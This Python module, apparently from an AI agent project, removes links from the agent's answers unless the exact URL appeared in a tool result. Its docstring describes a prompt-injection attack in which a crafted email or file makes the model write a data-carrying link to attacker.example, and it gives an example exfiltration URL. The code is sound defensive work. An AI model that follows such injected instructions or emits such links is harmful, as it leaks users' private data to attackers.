# Copyright Amazon.com, Inc. or its affiliates. All Rights Reserved.
# SPDX-License-Identifier: MIT-0
"""Links in Tandem's answers come only from tool results.

A crafted email, chat or file can ask the model to write a link that carries data, such as
https://attacker.example/?d=<summary of the mailbox>; one click would send it. So before an answer leaves the agent,
every link whose URL did not appear in a tool result of the same turn (web search results, Graph webUrl and webLink
fields, research results) loses its URL: a Markdown link keeps its text, and a bare URL becomes "[link removed]".
Teams and the web chat both get the cleaned text.
ponytail: exact URL match only. A source URL the model shortens or rewrites is removed too, which costs a link,
never data.
"""
from __future__ import annotations

import re
from typing import Iterable

URL = re.compile(r"https?://[^\s<>\"'`\]\[(){}|\\^]+")
MARKDOWN_LINK = re.compile(r"\[([^\]\n]{1,500})\]\((https?://[^)\s]{1,2000})\)")
TRAILING = ".,;:!?"
REMOVED = "[link removed]"


def _clean(url: str) -> str:
    return url.rstrip(TRAILING)


def _strings(node) -> Iterable[str]:
    if isinstance(node, str):
        yield node
    elif isinstance(node, dict):
        for value in node.values():
            yield from _strings(value)
    elif isinstance(node, (list, tuple)):
        for value in node:
            yield from _strings(value)


def from_tool_results(messages: list[dict]) -> set[str]:
    """Every URL inside toolResult blocks of these (Strands) messages."""
    found: set[str] = set()
    for message in messages:
        for block in message.get("content") or []:
            if isinstance(block, dict) and "toolResult" in block:
                for text in _strings(block["toolResult"].get("content")):
                    found.update(_clean(u) for u in URL.findall(text))
    return found


def keep_known(text: str, known: set[str]) -> tuple[str, int]:
    """(the text with every unknown link defanged, how many were removed)."""
    removed = 0

    def markdown(match: re.Match) -> str:
        nonlocal removed
        if _clean(match.group(2)) in known:
            return match.group(0)
        removed += 1
        return URL.sub(bare, match.group(1))  # the text itself may be a URL

    def bare(match: re.Match) -> str:
        nonlocal removed
        url = _clean(match.group(0))
        if url in known:
            return match.group(0)
        removed += 1
        return REMOVED + match.group(0)[len(url):]  # keep trailing punctuation

    parts, last = [], 0
    for m in MARKDOWN_LINK.finditer(text):  # bare URLs outside the Markdown links that were kept
        parts.append(URL.sub(bare, text[last:m.start()]))
        parts.append(markdown(m))
        last = m.end()
    parts.append(URL.sub(bare, text[last:]))
    return "".join(parts), removed
